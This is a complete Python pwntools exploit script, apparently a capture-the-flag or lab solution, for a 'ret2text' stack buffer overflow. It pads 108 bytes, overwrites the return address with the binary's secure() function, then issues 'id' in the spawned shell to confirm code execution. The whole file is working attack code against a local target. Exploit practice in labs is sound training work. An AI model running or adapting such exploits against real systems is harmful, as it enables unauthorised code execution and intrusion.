#!/usr/bin/env python3
# ret2text
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2text"
OFFSET = 108

elf = ELF(BIN)
secure = elf.symbols["secure"]
log.success("secure() = %#x" % secure)

p = process(BIN)
p.recvuntil(b"Try to get it!\n")

payload = flat(b"A" * OFFSET, secure)
log.info("payload = %d bytes" % len(payload))
p.sendline(payload)

p.sendline(b"id; echo RET2TEXT_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
